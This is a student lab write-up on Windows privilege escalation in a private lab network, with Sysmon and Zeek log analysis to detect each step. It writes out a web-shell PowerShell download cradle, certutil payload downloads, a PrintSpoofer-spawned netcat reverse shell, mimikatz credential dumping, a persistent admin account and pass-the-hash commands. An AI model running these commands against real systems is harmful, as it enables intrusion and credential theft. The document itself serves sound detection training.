## Lab Overview 

In today’s lab, you will perform the following:
* Deploy and interact with different shells (PowerShell, ASP.NET, Netcast)
* Enumerate privileges (e.g., SeImpersonatePrivilege) on compromised Windows systems
* Exploit impersonation vulnerabilities using tools like PrintSpoofer to escalate to SYSTEM
* Dump credentials using mimikatz
* Create a persistent admin account
* Analyze and detect key indicators of privilege escalation using Sysmon logs

## Task #1 — Exploiting SeImpersonatePrivilege to Gain SYSTEM Access

**Step 1:**

Start a netcat listener. Then using the same given reverse shell script from last lab we will start our reverse shell. 

```
nc -lnvp 8080
```

Then in a browser: 

```
http://192.168.56.22/upload/shell.aspx?cmd=powershell.exe%20-exec%20Bypass%20-noexit%20-C%20%22IEX%20(New-Object%20Net.WebClient).DownloadString(%27http://192.168.56.50/revshell.ps1%27)%22
```

Then we will be connected again: 

![{89BE6051-857F-4BD4-9A3C-2B9799A4D80A}](https://github.com/user-attachments/assets/7db1bdf5-38e6-44c2-8b8b-e707dd3645f1)


**Step 2: Confirm Foothold + SeimpersonatePrivilege**

Once you have access, using your reverse shell, check your user account and the privileges you currently have using ‘whoami’ and ‘whoami /priv’ commands as seen below.

![{5EB44E43-9659-47BC-BC99-38A6E67311FA}](https://github.com/user-attachments/assets/d9a01cf3-3b73-4996-b84e-0c4931fbcf74)

Confirm that SeImpersonatePrivilege is enabled

**Step 3: Upload PrintSpoofer & Windows Netcat**

From your attacker system (assuming your local HTTP server is still running):


```
certutil -urlcache -split -f "http://192.168.56.50/PrintSpoofer64.exe" C:\Windows\Temp\PrintSpoofer.exe

certutil -urlcache -split -f "http://192.168.56.50/nc64.exe" C:\Windows\Temp\nc.exe
```

**Step 4: Exploit Impersonation to Gain SYSTEM**

First, on your Kali system, open another terminal and start a new Netcat listener as seen below:

![{726C969D-9246-4B39-93DE-80B8D6C9FE91}](https://github.com/user-attachments/assets/8872c2f0-1243-4fa1-8def-4f0fc854de03)

Now using your reverse shell, let’s escalate our user’s privileges using PrintSpoofer and use it to spawn a new CMD Shell, but with escalated privileges. This can be done using the command below: 

```
C:\Windows\Temp\PrintSpoofer.exe -c “C:\Windows\Temp\nc.exe 192.168.56.50 4444 -e cmd.exe”
```

**Step 5: Finding the Evidence:**

**Event ID 1** - Process Creation (cmd.exe with suspicious arguments): 

![{80B3CDE1-BBB5-4044-A5C3-BF82407ACD6E}](https://github.com/user-attachments/assets/9ca8c584-e50a-44f7-88d7-6cacb59b6b95)

In this first screenshot we see that this is netcat (nc.exe) being used to initiate a reverse shell. It connects to 192.168.56.50 on port 4444 and upon successful execution it spawns a cmd.exe shell. This would give the attacker at 192.168.56.50 remote access to the victims command prompt. We can also see parent process runs as NT Authority\System which tells us this is running with very high privilege.

![{DC05474F-DD1C-4271-91CB-416BFC7593BD}](https://github.com/user-attachments/assets/9a6c2218-17a9-4aa0-b18a-0818b1bd18e5)

In this event we can see that powershell is downloading and executing a reverse shell script - we know this because we know the name of the script and it quite literally says “revshell” meaning reverse shell. If I were an attacker I would obviously label something like this a lot differently. 

**Event ID 17** - Pipe Creation: 

![{1D1546DF-80A0-4C4F-90EF-520816EDDCBA}](https://github.com/user-attachments/assets/575fc660-b81f-43d6-9a63-d8ec0a1bf7af)

This event confirms that powershell was invoked through IIS and created a communication pipe which is part of the reverse shell that we just identified in event id 1. This is another strong indicator of remote code execution via a web shell. 

**Event ID 10** - Process Accessed

![{DB55073B-340A-4FF1-A854-FCB055EFE26B}](https://github.com/user-attachments/assets/58a23051-0511-420b-8ee5-aaa89d234b02)


This event shows that printspoofer.exe accessed the memory of nc.exe which is being used for a reverse shell. This shows us that an attacker used PrintSpoofer to elevate the Netcar process to system level privileges. 

**Event ID 3** -  Network Connection

![{28C0C35F-0136-419B-9DFB-899382E7679E}](https://github.com/user-attachments/assets/af93f132-12b2-426b-ba6d-2b28fb830ddf)

This event shows us a network connection between our victim server (192.168.56.22) and our attacking machine (192.168.56.50) using netcat or nc.exe

**Event ID 11** - File Creation: 

![{F4209224-3CBB-4FE7-BBFC-8DAC06FFE53B}](https://github.com/user-attachments/assets/0111ff0c-fd84-4f93-9c5f-cce667417766)

This event shows us that a powershell process running under IIS user created a suspicious script file in the C:\Windows\Temp directory. 

**Event ID 7** -  Image Loaded

![{CD2F9CCD-4758-441D-87D1-F1E582D4CA6C}](https://github.com/user-attachments/assets/2165d0e6-fa8e-4932-882b-72f8d8862035)

![{C93D8024-4C96-4EDE-9488-1FCBB28B16D0}](https://github.com/user-attachments/assets/3391f806-5d7e-4a15-8ea5-9ebe19683dd2)

These two events show that both Netcat and PrintSpoofer processes were loaded. 

**Event ID 4672** -  Special Privileges assigned

![{B74E56A9-00D1-4E48-83D4-23F78C32461C}](https://github.com/user-attachments/assets/60fd3a20-1ff4-449b-a161-055368891233)

This shows us that at around the same time of the other attacks there was NT System login with the highest level privileges. 

## Task #2 — Dumping Hashes using Mimikatz

In this task we will be using Mimikatz which is a very well known tool to dump the hashes on our target system and then later on use them to perform lateral movement.

**Step 1: Uploading Mimikatz**

Upload the mimikatz executable given:

```certutil -urlcache -split -f "http://192.168.56.50/mimikatz.exe" C:\Windows\Temp\mimikatz.exe```

Then in our shell as system navigate to the directory “C:\Windows\Temp” and run the mimikatz: 

![{1933A284-BE91-455F-8B5C-032BB8122285}](https://github.com/user-attachments/assets/289dedf1-aafc-4805-b80e-f8825ed0cad0)

**Step 2: Establish Persistence**

Create a user and add it to the administrators group

![{63E8F965-5787-4741-BB21-E1A673F01284}](https://github.com/user-attachments/assets/b38e8e4f-4086-430c-af93-d2d2ad0b083b)

![{FB10B1F2-EA30-445B-A431-4F4D2F404C82}](https://github.com/user-attachments/assets/c3a94945-eec0-47fd-bf57-46564a75079b)

Find a way to add this user to the Remote Desktop group and login remotely and provide a screenshot showing successful login using hacker into your SRV02 server: 

![{20E9DE3C-6969-4D59-BBE5-84391047F215}](https://github.com/user-attachments/assets/15aed036-ea93-4e38-946f-7aada9b5eb3b)

Then I went into DC02 and went to remote desktop connection and did the following: 

![{677F92E8-4F45-4078-8499-BEA5A28C6EC7}](https://github.com/user-attachments/assets/1554edb2-75c2-417f-bdbe-d5168e28ccec)

**Step 3: Evidence**

**Event ID 10**: Process Accessed (LSASS access)

![{86188546-9488-4C0F-ABFB-C61CB03ACFF2}](https://github.com/user-attachments/assets/310cf645-759f-4fb3-92ce-49132fa75a75)

This sysmon event clearly confirms credential dumping using mimikatz. 

**Event ID 1:** Process Creation (mimikatz.exe) 

![{1DA29BFF-C142-4B11-AFBE-88487AEE7F18}](https://github.com/user-attachments/assets/6b072a52-999a-4382-9b62-b0975ab6234e)

This event confirms mimikatz.exe processed was excited and the full directory path. 

**Event ID 11: **File Creation (if logs turned on) 

![{D5F751DD-9B09-4327-A3EE-3103F3DF1220}](https://github.com/user-attachments/assets/34a9f900-326d-4d2c-aa39-ee79314ba5a9)

**Event ID 7 - Image Loaded:**

![{7AD8B474-C371-4BA3-BE42-F4BEA56F1044}](https://github.com/user-attachments/assets/c1773dbb-cc5a-48c2-97c8-6811b3770821)

**Event ID 4720 / 4732 :**

![{DD11D283-1FE8-450E-AFF2-6B009047A413}](https://github.com/user-attachments/assets/3e6343f9-640f-4e7a-a559-9aeab2d69671)

![{DB596523-6B1F-4D68-833B-7B9C4CAE6A6F}](https://github.com/user-attachments/assets/8b235b94-697e-4613-9ad7-25a1c552d99a)

![{9F389304-12B3-4E59-A851-AFAD8A23EFF5}](https://github.com/user-attachments/assets/d1425aa1-b34b-4e82-955e-e8a2c04338a8)

These three screenshots show us that a new user was added named ‘adiehacker’ and that the user was added to the administrators group and the remote desktop user groups. 

## Task #3 - Pass-the-Hash

**Step 1:**

Start zeek capture: 

![{6ACEFB77-B771-4C97-87C9-7B1D36AABC46}](https://github.com/user-attachments/assets/01ce9bd4-9118-468b-8794-8e1df351fb8a)

**Step 2:**

Using Impacket and CrackMapExec

```
impacket-psexec -hashes “:thehashvaluethatyouhavefoundusingmimikatz” administrator@192.168.56.22
```

```
crackmapexec smb 192.168.56.22 -H “:thehashvaluethatyouhavefoundusingmimikatz” -d ‘CASTELBLACK’ -u ‘administrator’ -x <remote-command-here>
```

![{DB91F122-6F33-4ECF-857F-627EBF9E3E5D}](https://github.com/user-attachments/assets/ada58746-8820-4731-b66a-e1a9868b7b04)

**Step 3:**

Show proof with zeek: 


We can find proof under two types of logs that were generated for us with zeek. 

If we look under our NTLM Log we can see that it shows successful NTLM authentication attempts. Each row shows a successful connection over SMB port 445 using the administrator account from 192.168.56.50 (attacking machine) to 192.168.56.22 (target machine): 


![{CA4F6893-4CE6-4620-99EB-EB4B2700A813}](https://github.com/user-attachments/assets/4805a0d4-771e-4a54-bf66-3b17343fcc33)

We can also see proof in our dce_rpc.log, in here it shows our target machine engaging in DCE/RPC: 

![{6E61D049-5AB2-40D3-9851-72CE90818B50}](https://github.com/user-attachments/assets/6ec883c1-b641-4fd8-aaf6-2cdf01a416a8)

NOw show proof in windows event logs: 

![{1F19831A-2177-4084-BCC8-E04626D9CE89}](https://github.com/user-attachments/assets/32cb0632-8a97-4f97-8e38-d42af0620af1)



